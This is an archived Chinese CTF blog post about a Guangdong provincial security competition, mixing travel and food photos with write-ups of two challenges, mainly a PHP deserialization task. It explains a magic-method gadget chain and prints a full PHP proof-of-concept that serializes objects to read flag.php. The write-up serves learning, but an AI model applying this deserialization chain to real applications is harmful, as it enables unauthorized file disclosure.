---
title: 再战:广东省计算机设计大赛网络与数据安全挑战赛!
author: RootReapers
blog_name: RootReapers
blog_url: https://blog.r00treapers.top/
source_url: https://blog.r00treapers.top/2026/06/29/182
published_at: '2026-06-29'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 未分类
summary: 今年二战省设计大赛,依旧是安恒出的题目 先分享一波日常先 去年是在清远,今年在惠州(坐车确实晕,一直没敢看手机) 到酒店先和零神(Ai大手子zero)面基了,
license: 版权归原作者所有
content_hash: sha256:7812a18ffc4098eaa0eb292fd5bede30833977b4a782b45628951657fb186a9f
---

> **原文标题**：再战:广东省计算机设计大赛网络与数据安全挑战赛!
> **作者 / 博客**：RootReapers（[RootReapers](https://blog.r00treapers.top/)）
> **原文链接**：<https://blog.r00treapers.top/2026/06/29/182>
> **发布日期**：2026-06-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**今年二战省设计大赛,依旧是安恒出的题目**

**先分享一波日常先**

**去年是在清远,今年在惠州(坐车确实晕,一直没敢看手机)**

---

**到酒店先和零神(Ai大手子zero)面基了,严肃学习中…**

![](./images/01.webp)

---

---

**和零神一起吃了个饭,这个鸡真的夯爆了!没吃过这么好吃的盐焗鸡**

![](./images/02.webp)

**(在某个农庄吃的,名字忘了)**

![](./images/03.webp)

(还有这个红烧肉!!!)

---

---

**晚上在酒店里研究题目,猜第二天会有什么题**

![](./images/04.webp)

---

---

---

**第二次成为参赛选手****✌**

![](./images/05.webp)

![](./images/06.webp)

**准备比赛了**

---

---

**战况**

![](./images/07.webp)

**Code share**

![](./images/08.webp)

**签到题**

**Ctrl+u就有flag**

![](./images/09.webp)

---

**Pooop**

**很简单的php反序列化**

![](./images/10.webp)

**打开题目能看到源码,复制到本地进行调试**

![](./images/11.webp)

**有三个类,FileReader,DataProcessor,OutPutHandler**

**首先FileReader里面写了一个read方法,判断文件是否存在,存在则读取并且输出**

![](./images/12.webp)

**但是这个方法不会自动调用,继续找利用点**

![](./images/13.webp)

**在DataProcessor可以发现有个process方法,DataProcessor的成员变量reader的read方法,是Public,可控,传入FileReader作为reader的值,即可调用FileReader的read,再继续找哪里调用了process**

---

**在DataProcessor的__tostring有发现调用,__tostring是一个魔术方法,在对象当作字符串输出时会触发调用,接下来找一个输出点即可,把DataProcessor对象作为输出内容即可**

![](./images/14.webp)

**往下找到OutPutHandler,发现有个render方法进行了输出**

![](./images/15.webp)

**输出的内容是processor,一个public的成员变量**

**创建一个DataProcessor的对象传入即可,触发输出(__tostring调用)**

**再往下可以发现__destruct调用render,__destruct在程序结束时会自动调用**

**由此形成闭环**

**__destruct调用render,render触发__tostring调用process,process调用read,read读取flag.php**

**以下是POC脚本**

```
//flag in flag.php

class FileReader {
    public $filename;
    public $content;

    public function __construct($filename = '') {
        $this->filename = $filename;
        $this->content = '';
    }

    public function read() {
        if (file_exists($this->filename)) {
            $this->content = file_get_contents($this->filename);
            echo $this->content;
            return $this->content;
        }
        return null;
    }

    public function __toString() {
        return $this->content;
    }
}

class DataProcessor {
    public $reader;
    public $data;

    public function __construct($reader = null, $data = null) {
        $this->reader = $reader;
        $this->data = $data;
    }

    public function process() {
        if ($this->reader !== null && method_exists($this->reader, 'read')) {
            return $this->reader->read();
        }
        return null;
    }

    public function __toString() {
        return $this->process();
    }
}

class OutputHandler {
    public $processor;
    public $format;

    public function __construct($processor = null, $format = 'text') {
        $this->processor = $processor;
        $this->format = $format;
    }

    public function render() {
        if ($this->processor === null) {
            return '';
        }

        $output = $this->processor;

        if ($this->format === 'html') {
            return '<pre>' . htmlspecialchars($output) . '</pre>';
        }

        return $output;
    }

    public function __destruct() {
        $this->render();
    }
}

$FR=new FileReader('flag.php');
$DP=new DataProcessor($FR,123);
$OH=new OutputHandler($DP,'html');
$a=serialize($OH);
echo $a;
unserialize($a);
?>
```

**反序列化后,Flag需要ctrl+u查看源代码得到**

![](./images/16.webp)
